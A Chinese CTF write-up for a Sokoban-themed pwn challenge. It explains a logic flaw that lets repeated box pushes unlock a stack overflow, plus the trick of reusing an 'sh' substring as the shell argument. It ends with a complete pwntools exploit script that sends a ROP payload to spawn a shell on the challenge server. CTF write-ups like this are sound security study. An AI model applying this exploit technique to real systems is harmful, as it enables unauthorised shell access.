---
tags:
  - 栈溢出
  - 程序逻辑漏洞
---
这道题真是有趣，学到了很多东西。

# 先看看IDA逆向
![Pasted image 20251230205227.png](<../pictures/Pasted image 20251230205227.png>)
这里可以看到，while循环里面的read是根本不可能溢出的，不过我们还是不太能确定这个程序的功能，所以先checksec一下然后再运行一下。只开了NX保护
![Pasted image 20251230210728.png](<../pictures/Pasted image 20251230210728.png>)
是个推箱子嗷，根据IDA，应该是把四个箱子全部推到指定位置，就可以让flag_num等于四，进而跳出死循环，进入下一步。**可以看到，在return语句里的read，可以触发栈溢出**。不过按照pwn的尿性，不可能就那么轻松物理推完箱子就给你栈溢出的。仔细看看地图，发现根本不可能推完全部。那我们的思考点就应该放在如何让flag_num能等于四了。

一开始我想着的是看看能不能修改flag_num，可以发现完全没漏洞。所以只能看看操作这个变量的程序有没有漏洞。

应该是在exec_and_update这里了，点进去看看：
![Pasted image 20251230211200.png](<../pictures/Pasted image 20251230211200.png>)
可以发现，这里的flag_num被加的条件很单一，就是只要当前位置等于固定位置，就执行加的操作。
**于是漏洞就找到了，我们只需要来回推可以推到终点的箱子，推四次就可以让flag_num等于4，进而得到后面栈溢出的使用权**

---
接下来该构造payload了，发现还差/bin/sh没找到地址，用了各种方法都没找到

<font size=5 color=ligblue>然而，这就是一个很有趣很创新的地方</font>

![Pasted image 20251230211524.png](<../pictures/Pasted image 20251230211524.png>)

注意这句话末尾其实就有个sh，我的天，让我有点震惊，于是sh的地址就是 `sh` 相对于这串字符串的位移。

于是大功告成！！！

exp:

```python
from pwn import *

context(arch='amd64', os='linux')
context.log_level = 'debug'

p = process('./pwn')
# gdb.attach(p, 'b *0x402723\nc')
p = remote('challenge.ilovectf.cn', 30011)

p.recvuntil(b'goal')
p.sendline(b'dd')
p.sendlineafter(b'goal',b'wwww')
p.sendlineafter(b'goal',b'd'*6)
p.sendlineafter(b'goal',b'ssss')
p.sendlineafter(b'goal',b'ddd')
p.sendlineafter(b'goal',b'wwww')
p.sendlineafter(b'goal',b'd')
p.sendlineafter(b'goal',b'sss')
p.sendlineafter(b'goal',b'a')
p.sendlineafter(b'goal',b's')
p.sendlineafter(b'goal',b'dd')

for i in range(2):
    p.sendlineafter(b'goal',b'w')
    p.sendlineafter(b'goal',b'dd')
    p.sendlineafter(b'goal',b's')
    p.sendlineafter(b'goal',b'a')
    p.sendlineafter(b'goal',b'w')
    p.sendlineafter(b'goal',b'aa')
    p.sendlineafter(b'goal',b's')
    p.sendlineafter(b'goal',b'd')

p.sendlineafter(b'goal',b'w')
p.sendlineafter(b'goal',b'dd')
p.sendlineafter(b'goal',b's')
p.sendlineafter(b'goal',b'a')
p.sendlineafter(b'goal',b'w')
p.sendlineafter(b'goal',b'aa')
p.sendlineafter(b'goal',b's')
p.sendlineafter(b'goal',b'd/bin/sh')

p.recvuntil(b'Congratulations to you!Give u a chance to sh')

payload = b'A' * 0x10 + p64(0) + p64(0x40264c) + p64(0x404112) + p64(0x40264c+1) + p64(0x4010e0)

p.sendline(payload)

p.interactive()

```